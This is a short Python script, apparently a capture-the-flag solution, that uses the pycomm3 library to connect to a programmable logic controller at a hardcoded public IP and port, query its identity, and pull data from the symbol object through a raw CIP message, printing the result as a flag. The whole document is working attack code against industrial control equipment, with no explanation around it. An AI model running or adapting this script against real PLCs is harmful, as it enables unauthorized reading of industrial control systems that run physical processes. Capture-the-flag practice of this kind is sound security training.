#!/usr/bin/env python3

from pycomm3 import LogixDriver, CIPDriver
from pycomm3.cip import Services, ClassCode

TARGET = '154.57.164.67:36118'

# Identify
identity = CIPDriver.list_identity(TARGET)
print(f"[*] {identity['vendor']} — {identity['product_name']}")

# Connect and read
plc = LogixDriver(TARGET, init_tags=False, init_program_tags=False)
plc.open()
resp = plc.generic_message(
    service=Services.get_attributes_all,
    class_code=ClassCode.symbol_object,
    instance=1,
)
flag = resp.value.decode('utf-16-le').rstrip('\x00')
print(f"[+] FLAG: {flag}")
plc.close()